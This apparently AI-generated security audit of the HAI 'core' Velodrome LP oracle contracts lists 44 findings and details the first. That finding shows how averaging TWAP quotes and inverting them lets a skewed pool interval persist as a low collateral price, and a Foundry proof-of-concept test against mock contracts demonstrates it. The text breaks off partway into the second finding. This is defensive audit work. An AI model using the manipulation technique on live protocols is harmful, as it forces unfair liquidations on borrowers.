<div align="center">
  <img src="https://app.zerocool.ai/assets/zero-cool-logo-gray-1024.svg" alt="Zero Cool logo" width="150" />

  <div style="font-size:36px; font-weight:700;">ZERO COOL</div>
  <div>
    <div style="font-size:20px;">Security Review</div>
    June 5, 2026<br />
    <code>58720af2a39838ab983435be8b05eecb1b59d4d7</code>
  </div>
</div>

# Core

The Zero Cool Security Review for Core repository identified 44 findings: 6 High, 15 Medium, 23 Low.
A follow-up fix review was completed, and follow-up commits introduced 11 new issues.
Resolution summary: 33 resolved, 11 acknowledged, and 0 unresolved.

<table>
  <tbody>
    <tr><td>Repository</td><td><a href="https://github.com/hai-on-op/core">https://github.com/hai-on-op/core</a></td></tr>
    <tr><td>Commit</td><td><a href="https://github.com/hai-on-op/core/commit/58720af2a39838ab983435be8b05eecb1b59d4d7">58720af2a39838ab983435be8b05eecb1b59d4d7</a></td></tr>
  </tbody>
</table>

## Findings

| ID | Finding | Status |
| --- | --- | --- |
| <span style="color:#f97316; font-weight:700; white-space:nowrap;">H-01</span> | [Single-feed TWAP inversion underreports missing-token prices and persists poisoned lows](#h-01-single-feed-twap-inversion-underreports-missing-token-prices-and-persists-poisoned-lows) | <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span> |
| <span style="color:#f97316; font-weight:700; white-space:nowrap;">H-02</span> | [Stale Velodrome TWAP ratios can overvalue one-feed LP collateral](#h-02-stale-velodrome-twap-ratios-can-overvalue-one-feed-lp-collateral) | <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span> |
| <span style="color:#f97316; font-weight:700; white-space:nowrap;">H-03</span> | [Pessimistic Velo lows are reused as auction sale prices after recovery](#h-03-pessimistic-velo-lows-are-reused-as-auction-sale-prices-after-recovery) | <span style="color:#6d28d9; font-weight:600; white-space:nowrap;">Acknowledged</span> |
| <span style="color:#f97316; font-weight:700; white-space:nowrap;">H-04</span> | [Stale cached vault share value can keep Velo vault collateral overpriced after losses](#h-04-stale-cached-vault-share-value-can-keep-velo-vault-collateral-overpriced-after-losses) | <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span> |
| <span style="color:#f97316; font-weight:700; white-space:nowrap;">H-05</span> | [Stable-pool depeg can zero Velo vault collateral prices and halt liquidations and auction settlement](#h-05-stable-pool-depeg-can-zero-velo-vault-collateral-prices-and-halt-liquidations-and-auction-settlement) | <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span> |
| <span style="color:#f97316; font-weight:700; white-space:nowrap;">H-06</span> | [Volatile single-feed Velo clamp returns valid stale-high collateral prices](#h-06-volatile-single-feed-velo-clamp-returns-valid-stale-high-collateral-prices) | <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span> |
| <span style="color:#eab308; font-weight:700; white-space:nowrap;">M-01</span> | [Yearn vault share prices are mis-scaled for non-18-decimal vault shares](#m-01-yearn-vault-share-prices-are-mis-scaled-for-non-18-decimal-vault-shares) | <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span> |
| <span style="color:#eab308; font-weight:700; white-space:nowrap;">M-02</span> | [Stale Velodrome observations can poison one-feed LP pricing](#m-02-stale-velodrome-observations-can-poison-one-feed-lp-pricing) | <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span> |
| <span style="color:#eab308; font-weight:700; white-space:nowrap;">M-03</span> | [Self-referential single-feed Velodrome TWAP can overvalue LP collateral](#m-03-self-referential-single-feed-velodrome-twap-can-overvalue-lp-collateral) | <span style="color:#6d28d9; font-weight:600; white-space:nowrap;">Acknowledged</span> |
| <span style="color:#eab308; font-weight:700; white-space:nowrap;">M-04</span> | [Stable LP pricing overvalues depegged Velodrome stable pools](#m-04-stable-lp-pricing-overvalues-depegged-velodrome-stable-pools) | <span style="color:#6d28d9; font-weight:600; white-space:nowrap;">Acknowledged</span> |
| <span style="color:#eab308; font-weight:700; white-space:nowrap;">M-05</span> | [Pessimistic LP pricing omits sequencer grace checks and reuses pre-outage lows](#m-05-pessimistic-lp-pricing-omits-sequencer-grace-checks-and-reuses-pre-outage-lows) | <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span> |
| <span style="color:#eab308; font-weight:700; white-space:nowrap;">M-06</span> | [Stale pessimistic operator observations can overvalue LP collateral](#m-06-stale-pessimistic-operator-observations-can-overvalue-lp-collateral) | <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span> |
| <span style="color:#eab308; font-weight:700; white-space:nowrap;">M-07</span> | [Stable TWAP derivative quantization overvalues one-feed stable pools](#m-07-stable-twap-derivative-quantization-overvalues-one-feed-stable-pools) | <span style="color:#6d28d9; font-weight:600; white-space:nowrap;">Acknowledged</span> |
| <span style="color:#eab308; font-weight:700; white-space:nowrap;">M-08</span> | [Reserve-average TWAP can inflate single-feed Velodrome LP collateral prices](#m-08-reserve-average-twap-can-inflate-single-feed-velodrome-lp-collateral-prices) | <span style="color:#6d28d9; font-weight:600; white-space:nowrap;">Acknowledged</span> |
| <span style="color:#eab308; font-weight:700; white-space:nowrap;">M-09</span> | [Same-pool TWAP can persist manipulated lows for single-feed Velodrome LPs](#m-09-same-pool-twap-can-persist-manipulated-lows-for-single-feed-velodrome-lps) | <span style="color:#6d28d9; font-weight:600; white-space:nowrap;">Acknowledged</span> |
| <span style="color:#eab308; font-weight:700; white-space:nowrap;">M-10</span> | [Single-feed LP pricing scales both assets by a stale Chainlink anchor](#m-10-single-feed-lp-pricing-scales-both-assets-by-a-stale-chainlink-anchor) | <span style="color:#6d28d9; font-weight:600; white-space:nowrap;">Acknowledged</span> |
| <span style="color:#eab308; font-weight:700; white-space:nowrap;">M-11</span> | [Single-feed volatile LP oracle mixes stale TWAP prices with current reserves](#m-11-single-feed-volatile-lp-oracle-mixes-stale-twap-prices-with-current-reserves) | <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span> |
| <span style="color:#eab308; font-weight:700; white-space:nowrap;">M-12</span> | [Transient vault donations can be cached as collateral value](#m-12-transient-vault-donations-can-be-cached-as-collateral-value) | <span style="color:#6d28d9; font-weight:600; white-space:nowrap;">Acknowledged</span> |
| <span style="color:#eab308; font-weight:700; white-space:nowrap;">M-13</span> | [Spot-reserve cap allows persistent underpricing in volatile single-feed Velo LP oracles](#m-13-spot-reserve-cap-allows-persistent-underpricing-in-volatile-single-feed-velo-lp-oracles) | <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span> |
| <span style="color:#eab308; font-weight:700; white-space:nowrap;">M-14</span> | [Stable-pool depegs do not invalidate cached pessimistic LP prices](#m-14-stable-pool-depegs-do-not-invalidate-cached-pessimistic-lp-prices) | <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span> |
| <span style="color:#eab308; font-weight:700; white-space:nowrap;">M-15</span> | [Volatile single-feed Velo pools can self-invalidate and zero collateral prices under normal spot/TWAP drift](#m-15-volatile-single-feed-velo-pools-can-self-invalidate-and-zero-collateral-prices-under-normal-spottwap-drift) | <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span> |
| <span style="color:#3b82f6; font-weight:700; white-space:nowrap;">L-01</span> | [Fixed tiny TWAP quote overvalues low-precision missing-feed tokens](#l-01-fixed-tiny-twap-quote-overvalues-low-precision-missing-feed-tokens) | <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span> |
| <span style="color:#3b82f6; font-weight:700; white-space:nowrap;">L-02</span> | [TWAP-derived stable-pool prices can prevent pessimistic LP updates](#l-02-twap-derived-stable-pool-prices-can-prevent-pessimistic-lp-updates) | <span style="color:#6d28d9; font-weight:600; white-space:nowrap;">Acknowledged</span> |
| <span style="color:#3b82f6; font-weight:700; white-space:nowrap;">L-03</span> | [Stable LP pricing can overflow at large valid reserve sizes](#l-03-stable-lp-pricing-can-overflow-at-large-valid-reserve-sizes) | <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span> |
| <span style="color:#3b82f6; font-weight:700; white-space:nowrap;">L-04</span> | [Recorded zero daily lows can be overwritten or ignored](#l-04-recorded-zero-daily-lows-can-be-overwritten-or-ignored) | <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span> |
| <span style="color:#3b82f6; font-weight:700; white-space:nowrap;">L-05</span> | [Stable LP oracle price can round to zero for sub-millidollar assets](#l-05-stable-lp-oracle-price-can-round-to-zero-for-sub-millidollar-assets) | <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span> |
| <span style="color:#3b82f6; font-weight:700; white-space:nowrap;">L-06</span> | [Stable single-feed TWAP can revert on very large reserve observations](#l-06-stable-single-feed-twap-can-revert-on-very-large-reserve-observations) | <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span> |
| <span style="color:#3b82f6; font-weight:700; white-space:nowrap;">L-07</span> | [TWAP-derived zero token price can be persisted as a daily low](#l-07-twap-derived-zero-token-price-can-be-persisted-as-a-daily-low) | <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span> |
| <span style="color:#3b82f6; font-weight:700; white-space:nowrap;">L-08</span> | [ERC4626 vault shares can be overvalued by fee-exclusive conversion](#l-08-erc4626-vault-shares-can-be-overvalued-by-fee-exclusive-conversion) | <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span> |
| <span style="color:#3b82f6; font-weight:700; white-space:nowrap;">L-09</span> | [Three-day pessimistic pricing can return before the three-day window is populated](#l-09-three-day-pessimistic-pricing-can-return-before-the-three-day-window-is-populated) | <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span> |
| <span style="color:#3b82f6; font-weight:700; white-space:nowrap;">L-10</span> | [Overflow-sized pool reserves can brick Velo LP oracle updates](#l-10-overflow-sized-pool-reserves-can-brick-velo-lp-oracle-updates) | <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span> |
| <span style="color:#3b82f6; font-weight:700; white-space:nowrap;">L-11</span> | [Pessimistic oracle expiry can leave stale collateral prices active](#l-11-pessimistic-oracle-expiry-can-leave-stale-collateral-prices-active) | <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span> |
| <span style="color:#3b82f6; font-weight:700; white-space:nowrap;">L-12</span> | [Single-feed daily-low cap can ratchet below the intended per-day 20% bound](#l-12-single-feed-daily-low-cap-can-ratchet-below-the-intended-per-day-20-bound) | <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span> |
| <span style="color:#3b82f6; font-weight:700; white-space:nowrap;">L-13</span> | [Volatile reserve scaling can zero a nonzero LP price and stale the pessimistic oracle](#l-13-volatile-reserve-scaling-can-zero-a-nonzero-lp-price-and-stale-the-pessimistic-oracle) | <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span> |
| <span style="color:#3b82f6; font-weight:700; white-space:nowrap;">L-14</span> | [Stable-pool peg check ignores cross-feed timestamp skew](#l-14-stable-pool-peg-check-ignores-cross-feed-timestamp-skew) | <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span> |
| <span style="color:#3b82f6; font-weight:700; white-space:nowrap;">L-15</span> | [OracleJob reverts away delayed-oracle invalidation for Velo vault collateral](#l-15-oraclejob-reverts-away-delayed-oracle-invalidation-for-velo-vault-collateral) | <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span> |
| <span style="color:#3b82f6; font-weight:700; white-space:nowrap;">L-16</span> | [Single-feed downside clamp is skipped on the first update after a missed day](#l-16-single-feed-downside-clamp-is-skipped-on-the-first-update-after-a-missed-day) | <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span> |
| <span style="color:#3b82f6; font-weight:700; white-space:nowrap;">L-17</span> | [Permissionless no-op relayer updates can delay vault collateral repricing](#l-17-permissionless-no-op-relayer-updates-can-delay-vault-collateral-repricing) | <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span> |
| <span style="color:#3b82f6; font-weight:700; white-space:nowrap;">L-18</span> | [Single-feed recovery gating does not require a fully post-recovery TWAP window](#l-18-single-feed-recovery-gating-does-not-require-a-fully-post-recovery-twap-window) | <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span> |
| <span style="color:#3b82f6; font-weight:700; white-space:nowrap;">L-19</span> | [Per-sample TWAP flooring can zero out the minimum representable derived price](#l-19-per-sample-twap-flooring-can-zero-out-the-minimum-representable-derived-price) | <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span> |
| <span style="color:#3b82f6; font-weight:700; white-space:nowrap;">L-20</span> | [Volatile single-feed downside clamp can preserve stale higher collateral prices](#l-20-volatile-single-feed-downside-clamp-can-preserve-stale-higher-collateral-prices) | <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span> |
| <span style="color:#3b82f6; font-weight:700; white-space:nowrap;">L-21</span> | [Single-feed crash guard can preserve an overstated pessimistic LP price after a sharp drop](#l-21-single-feed-crash-guard-can-preserve-an-overstated-pessimistic-lp-price-after-a-sharp-drop) | <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span> |
| <span style="color:#3b82f6; font-weight:700; white-space:nowrap;">L-22</span> | [Single-feed Velodrome TWAP pricing misweights variable observation intervals](#l-22-single-feed-velodrome-twap-pricing-misweights-variable-observation-intervals) | <span style="color:#6d28d9; font-weight:600; white-space:nowrap;">Acknowledged</span> |
| <span style="color:#3b82f6; font-weight:700; white-space:nowrap;">L-23</span> | [Oracle migration resets Velo vault PPS throttle state and allows an immediate one-step price jump](#l-23-oracle-migration-resets-velo-vault-pps-throttle-state-and-allows-an-immediate-one-step-price-jump) | <span style="color:#6d28d9; font-weight:600; white-space:nowrap;">Acknowledged</span> |

## Fix Review

<table>
  <tbody>
    <tr><td>Repository</td><td><a href="https://github.com/hai-on-op/core">https://github.com/hai-on-op/core</a></td></tr>
    <tr><td>Commit</td><td>Commit not captured.</td></tr>
  </tbody>
</table>

<table>
  <tbody>
    <tr><td>Repository</td><td><a href="https://github.com/hai-on-op/core">https://github.com/hai-on-op/core</a></td></tr>
    <tr><td>Commit</td><td>Commit not captured.</td></tr>
  </tbody>
</table>

### Scope

Branch: feat/update-pessimistic-velo-single-oracle

```text
docs/src/detailed/intro/hai.md
docs/src/detailed/intro/protocol.md
docs/src/detailed/modules/oracle_relayer.md
src/contracts/oracles/PessimisticVeloSingleOracle.sol
src/interfaces/external/IVeloPool.sol
src/interfaces/external/IYearnVaultV2.sol
src/interfaces/oracles/IChainlinkOracle.sol
src/libraries/FixedPointMathLib.sol
src/libraries/ShareValueHelper.sol
```

<a id="h-01-single-feed-twap-inversion-underreports-missing-token-prices-and-persists-poisoned-lows"></a>

## <span style="color:#f97316; font-weight:700;">H-01</span> Single-feed TWAP inversion underreports missing-token prices and persists poisoned lows

Status: <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span>

Severity: <span style="color:#f97316; font-weight:600;">High</span> ≈ Impact: <span style="color:#f97316; font-weight:600;">High</span> × Likelihood: <span style="color:#eab308; font-weight:600;">Medium</span>

### Summary
When a Velodrome LP oracle is configured with only one Chainlink feed, the contract derives the other token's price by averaging marginal quotes across TWAP observations and then inverting the result. A single skewed observation interval can depress the derived price far below the correct time-weighted value, and if an approved operator records the price while the skew remains in the TWAP window, the undervalued LP price persists as the daily low and continues to affect pessimistic pricing for two to three days after the pool normalizes.

### Description
The oracle uses `getTwapPrice()` at `PessimisticVeloSingleOracle.sol:323-346` to compute an arithmetic average of marginal output amounts across Velodrome observation points. For each sample, the function calls `_getMarginalAmountOut()` with the average reserves from that interval and accumulates the result. After iterating through all samples, it divides the sum by the number of points to produce an averaged quote.

When only one pool token has a Chainlink feed, `getTokenPrices()` at `PessimisticVeloSingleOracle.sol:349-363` derives the missing token's USD price by inverting this averaged quote. For example, if token0 has a Chainlink feed and token1 does not, the code computes `price1 = (price0 * decimals1) / (getTwapPrice(token0, decimals0 / 100) * 100)`. The inverse operation is applied when token1 has the feed.

This approach does not produce a time-weighted price for the missing token. The economically correct calculation would average the per-sample inverse prices—computing each interval's missing-token price from that interval's reserves and then averaging those prices. Instead, the contract averages the forward quotes and inverts the average. When the pool ratio is temporarily skewed, a single high-quote outlier can dominate the averaged denominator and suppress the derived missing-token price by orders of magnitude. For instance, if three samples report a 1:1 marginal quote and one sample reports 100:1, the averaged quote is 25.75:1, yielding an inverted price around 0.039, while the correct averaged inverse price would be approximately 0.75.

After computing the token prices, `_getFairReservesPricing()` uses them to value the LP position. The `_updatePrice()` function at `PessimisticVeloSingleOracle.sol:380-394` records this LP price as `dailyLow[day]` if it is lower than any previously stored value that day. Once stored, `_getAdjustedPrice()` at `PessimisticVeloSingleOracle.sol:401-428` returns this daily low for pessimistic pricing queries, comparing today's low, yesterday's low, and optionally the day-before-yesterday's low to select the minimum. The stored low remains in effect for the configured two-day or three-day window even after the pool ratio and TWAP have normalized, allowing downstream consumers to retrieve an artificially depressed collateral price long after the temporary skew has passed.

### Impact Explanation
For a Velodrome LP oracle configured with only one Chainlink feed, a temporary skew in the AMM observations can make the derived price of the non-Chainlink token far lower than the correct time-weighted missing-token price. If an approved updater records the price while the skewed interval remains in the TWAP window, the depressed LP price is stored as `dailyLow` and remains returned by pessimistic pricing for the two-day or three-day low window. The provided proof-of-concept shows current LP pricing returning 200000000 while pessimistic pricing still returns the persisted low 39413170 after observations normalize; a modeled 150% collateral check is healthy at the current price but liquidatable at the persisted low. In a downstream collateral or oracle-relayer integration, this can cause artificial liquidations and borrower loss for the affected LP or Yearn vault collateral.

### Likelihood Explanation
Exploitation does not require oracle owner or operator privileges, but it is constrained. The oracle must be deployed for a pool with exactly one Chainlink-backed token, downstream consumers must use pessimistic pricing, the attacker must economically skew Velodrome reserves through at least one finalized observation interval, and a normal approved keeper must call `updatePrice()` while that interval is still sampled.

### Affected Code
<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:323-346](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L323-L346)

</summary>

```solidity
  function getTwapPrice(address _token, uint256 _tokenAmount) public view returns (uint256 twapPrice) {
    IVeloPool poolContract = IVeloPool(pool);

    uint256 length = poolContract.observationLength() - 1;
    uint256 i = length - points;

    for (; i < length;) {
      IVeloPool.Observation memory nextObservation = poolContract.observations(i + 1);
      IVeloPool.Observation memory currentObservation = poolContract.observations(i);
      uint256 timeElapsed = nextObservation.timestamp - currentObservation.timestamp;
      uint256 reserve0Average =
        (nextObservation.reserve0Cumulative - currentObservation.reserve0Cumulative) / timeElapsed;
      uint256 reserve1Average =
        (nextObservation.reserve1Cumulative - currentObservation.reserve1Cumulative) / timeElapsed;

      twapPrice += _getMarginalAmountOut(_token, _tokenAmount, reserve0Average, reserve1Average);

      unchecked {
        i++;
      }
    }

    twapPrice /= points;
  }
```
</details>

  - `getTwapPrice()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:349-363](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L349-L363)

</summary>

```solidity
  function getTokenPrices() public view returns (uint256 price0, uint256 price1) {
    // check if we have chainlink feeds or TWAP for each token
    if (token0Feed != address(0)) {
      price0 = getChainlinkPrice(0); // returned with 8 decimals
      if (token1Feed != address(0)) {
        price1 = getChainlinkPrice(1); // returned with 8 decimals
      } else {
        // get twap price for token1. this is the amount of token1 we would get from 0.01 token0
        price1 = (price0 * decimals1) / (getTwapPrice(token0, decimals0 / 100) * 100);
      }
    } else if (token1Feed != address(0)) {
      price1 = getChainlinkPrice(1); // returned with 8 decimals
      // get twap price for token0. this is the amount of token0 we would get from 0.01 token1
      price0 = (price1 * decimals0) / (getTwapPrice(token1, decimals1 / 100) * 100);
    }
```
</details>

  - `getTokenPrices()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:380-394](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L380-L394)

</summary>

```solidity
  function _updatePrice() internal {
    // get current fair reserves pricing
    uint256 currentPrice = _getFairReservesPricing(pool);

    // increment our counter whether we store the price or not
    uint256 day = currentDay();
    dailyUpdates[day] += 1;

    // store price if it's today's low
    uint256 todaysLow = dailyLow[day];
    if (todaysLow == 0 || currentPrice < todaysLow) {
      dailyLow[day] = currentPrice;
      emit RecordDailyLow(currentPrice);
    }
  }
```
</details>

  - `_updatePrice()`
  - `dailyLow`
  - `dailyUpdates`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:401-428](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L401-L428)

</summary>

```solidity
  function _getAdjustedPrice(address _pool) internal view returns (uint256 adjustedPrice) {
    // start off with our standard price
    uint256 day = currentDay();

    // if we haven't updated yet today, pretend it's yesterday instead
    if (dailyUpdates[day] == 0) {
      day -= 1;
      if (dailyUpdates[day] == 0) {
        revert NoRecentPriceUpdates();
      }
    }

    // get today's low
    uint256 todaysLow = dailyLow[day];

    // get yesterday's low
    uint256 yesterdaysLow = dailyLow[day - 1];

    // calculate price based on two-day low
    adjustedPrice = todaysLow > yesterdaysLow && yesterdaysLow > 0 ? yesterdaysLow : todaysLow;

    // if using three-day low, compare again
    if (useThreeDayLow) {
      uint256 dayBeforeYesterdaysLow = dailyLow[day - 2];
      adjustedPrice =
        adjustedPrice > dayBeforeYesterdaysLow && dayBeforeYesterdaysLow > 0 ? dayBeforeYesterdaysLow : adjustedPrice;
    }
  }
```
</details>

  - `_getAdjustedPrice()`

### Recommendation
In the single-feed path, average prices in the direction actually needed instead of inverting an averaged quote. For example, when token0 has Chainlink and token1 is missing, derive token1's price from per-sample token1-to-token0 marginal prices and average those values; do the analogous calculation when token1 has Chainlink. One approach is to refactor `getTwapPrice()` to accept a direction flag and return either the averaged forward quote or the averaged inverse price depending on the caller's needs:

```solidity
function getTwapPriceInverse(address _token, uint256 _tokenAmount) internal view returns (uint256 twapPrice) {
  IVeloPool poolContract = IVeloPool(pool);
  uint256 length = poolContract.observationLength() - 1;
  uint256 i = length - points;

  for (; i < length;) {
    IVeloPool.Observation memory nextObservation = poolContract.observations(i + 1);
    IVeloPool.Observation memory currentObservation = poolContract.observations(i);
    uint256 timeElapsed = nextObservation.timestamp - currentObservation.timestamp;
    uint256 reserve0Average =
      (nextObservation.reserve0Cumulative - currentObservation.reserve0Cumulative) / timeElapsed;
    uint256 reserve1Average =
      (nextObservation.reserve1Cumulative - currentObservation.reserve1Cumulative) / timeElapsed;

    uint256 amountOut = _getMarginalAmountOut(_token, _tokenAmount, reserve0Average, reserve1Average);
    // Average the inverse price instead of the forward quote
    twapPrice += (_tokenAmount * 1e18) / amountOut;

    unchecked {
      i++;
    }
  }

  twapPrice /= points;
}
```

Then call this inverse-averaging helper when computing the missing token's price in `getTokenPrices()`. Add deviation bounds or circuit breakers before recording a new daily low to prevent persisting outliers that differ significantly from recent stored values or current Chainlink-backed token prices. Consider requiring both tokens to have Chainlink feeds for collateral types where pessimistic pricing controls liquidations, as the single-feed TWAP path introduces additional manipulation surface. Emit enough data in update events for operators to validate the derived token price and reject abnormal updates off-chain before calling `updatePrice()`.

### Proof-of-Concept
<details>
<summary>`test/poc/SingleFeedTwapPersistencePoC.t.sol`:</summary>

```solidity
// SPDX-License-Identifier: GPL-3.0
pragma solidity 0.8.20;

import {PessimisticVeloSingleOracle} from '@contracts/oracles/PessimisticVeloSingleOracle.sol';
import {PoCBase, MockChainlinkFeed, MockVeloPool} from './PoC.t.sol';

/// @notice PoC for: Single-feed TWAP pricing averages quotes and then inverts
///         the average, allowing a temporary AMM skew to be persisted as an
///         artificially low pessimistic LP price.
contract SingleFeedTwapPersistencePoC is PoCBase {
  uint256 internal constant USDC_PRICE_8_DECIMALS = 100_000_000;
  uint256 internal constant NORMAL_USDC_RESERVE = 1_000_000e6;
  uint256 internal constant NORMAL_VELO_RESERVE = 1_000_000e18;
  address internal constant ATTACKER = address(0xA77A);
  address internal constant OPERATOR = address(0xB0B);

  function test_singleFeedTwapUnderpricePersistsAsDailyLow() public {
    vm.warp(10 days);
    _mockSequencerUp();

    MockVeloPool veloUsdcPool = _newMockPool(USDC, VELO, false, 1e6, 1e18);
    veloUsdcPool.setTotalSupply(1_000_000e18);

    MockChainlinkFeed usdcFeed = _newFeed(int256(USDC_PRICE_8_DECIMALS));
    PessimisticVeloSingleOracle oracle =
      _deployOracle(address(veloUsdcPool), address(usdcFeed), address(0), POINTS);
    oracle.setOperator(OPERATOR, true);

    // Four finalized Velodrome TWAP windows.  The first window is attacker-skewed
    // to 100 VELO/USDC; the next three and the current pool reserves are normal
    // at 1 VELO/USDC.  This matches the realistic case where an attacker restores
    // spot liquidity after one observation interval, but the bad interval remains
    // in the oracle's TWAP window.
    uint256[] memory r0 = new uint256[](POINTS);
    uint256[] memory r1 = new uint256[](POINTS);
    r0[0] = 10_000e6;
    r1[0] = NORMAL_VELO_RESERVE;
    for (uint256 i = 1; i < POINTS; i++) {
      r0[i] = NORMAL_USDC_RESERVE;
      r1[i] = NORMAL_VELO_RESERVE;
    }
    // Harness shortcut: directly install the observation history that an
    // unprivileged attacker can create economically by trading against the AMM
    // and holding the skew through one finalized 30-minute observation window.
    // The attacker is not granted oracle owner/operator powers.
    vm.prank(ATTACKER);
    veloUsdcPool.setObservationsWithReserves(r0, r1, 30 minutes);

    (, uint256 implementedVeloPrice) = oracle.getTokenPrices();
    uint256 correctAverageVeloPrice = _correctAverageMissingTokenPrice(r0, r1);

    emit log_named_uint('implemented VELO price, 8 decimals', implementedVeloPrice);
    emit log_named_uint('correct averaged VELO price, 8 decimals', correctAverageVeloPrice);

    // The vulnerable formula computes price0 / average(VELO per USDC).  The
    // correct TWAP price is average(price0 / (VELO per USDC)).  One high-quote
    // outlier therefore depresses the implemented missing-token price ~19x here.
    assertLt(implementedVeloPrice * 10, correctAverageVeloPrice);

    // A normal approved keeper/operator records the day's low while the skewed
    // interval is still inside the TWAP window.
    vm.prank(OPERATOR);
    oracle.updatePrice();
    uint256 persistedManipulatedLow = oracle.dailyLow(oracle.currentDay());

    // The pool later has a fully normal TWAP again, and the Chainlink feed has
    // also refreshed.  The persisted low still affects the next day's
    // pessimistic price because _getAdjustedPrice falls back to yesterday's low.
    veloUsdcPool.setConstantObservations(NORMAL_USDC_RESERVE, NORMAL_VELO_RESERVE, POINTS + 1);
    vm.warp(block.timestamp + 1 days);
    usdcFeed.set(int256(USDC_PRICE_8_DECIMALS), block.timestamp);
    uint256 currentNormalizedPrice = oracle.getCurrentPoolPrice(false);
    uint256 pessimisticPersistedPrice = oracle.getCurrentPoolPrice(true);

    emit log_named_uint('current normalized LP price, 8 decimals', currentNormalizedPrice);
    emit log_named_uint('persisted pessimistic LP price, 8 decimals', pessimisticPersistedPrice);

    // Impact: after the AMM normalizes, ordinary price reads are back to fair
    // value, but pessimistic pricing still returns the underpriced stored low.
    assertEq(pessimisticPersistedPrice, persistedManipulatedLow);
    assertLt(pessimisticPersistedPrice * 5, currentNormalizedPrice);

    // A downstream collateral check at a 150% collateralization requirement would
    // mark the same 1 LP-token position safe at the real/current price but unsafe
    // against the persisted oracle low.
    uint256 debt = (currentNormalizedPrice * 60) / 100;
    assertGe(currentNormalizedPrice * 100, debt * 150, 'healthy at current price');
    assertLt(pessimisticPersistedPrice * 100, debt * 150, 'liquidatable at persisted low');
  }

  function _correctAverageMissingTokenPrice(
    uint256[] memory reserve0,
    uint256[] memory reserve1
  ) internal pure returns (uint256 averagePrice) {
    uint256 amountIn = 1e6 / 100; // the oracle's 0.01-USDC pricing notional
    for (uint256 i = 0; i < reserve0.length; i++) {
      uint256 amountOut = (amountIn * reserve1[i]) / reserve0[i];
      averagePrice += (USDC_PRICE_8_DECIMALS * 1e18) / (amountOut * 100);
    }
    averagePrice /= reserve0.length;
  }
}
```
</details>

**Command:**

`forge test --match-path test/poc/SingleFeedTwapPersistencePoC.t.sol -vvv`

**Impact:**

The PoC passes and demonstrates that a single skewed TWAP interval causes the oracle to derive a much lower missing-token price, then persists the resulting depressed LP valuation as the daily low. After the pool returns to normal, current LP pricing is 200000000 while pessimistic pricing still returns the persisted low 39413170, enough to make a modeled collateral position liquidatable despite being healthy at the normalized price.

<a id="h-02-stale-velodrome-twap-ratios-can-overvalue-one-feed-lp-collateral"></a>

## <span style="color:#f97316; font-weight:700;">H-02</span> Stale Velodrome TWAP ratios can overvalue one-feed LP collateral

Status: <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span>

Severity: <span style="color:#f97316; font-weight:600;">High</span> ≈ Impact: <span style="color:#f97316; font-weight:600;">High</span> × Likelihood: <span style="color:#eab308; font-weight:600;">Medium</span>

### Summary
When only one pool token has a Chainlink feed, the oracle derives the other token's USD price by combining the anchored token's fresh Chainlink price with a Velodrome TWAP-derived reserve ratio. The TWAP computation averages the last configured number of stored observations without checking maximum age of the oldest observation, expected interval cadence, or alignment between observation timestamps and the Chainlink update time. A fresh Chainlink anchor can be combined with stale-weighted observation intervals that still reflect pre-move reserve ratios, materially inflating the derived price and the resulting LP token valuation used for collateral decisions.

### Description
The `getTokenPrices()` function in `PessimisticVeloSingleOracle.sol:353-364` supports single-feed configurations where only one pool token has a Chainlink oracle. When `token0Feed` exists but `token1Feed` is zero, the contract derives `price1` by multiplying the Chainlink `price0` by `decimals1` and dividing by `getTwapPrice(token0, decimals0 / 100) * 100`. The symmetric path applies when only `token1Feed` is configured.

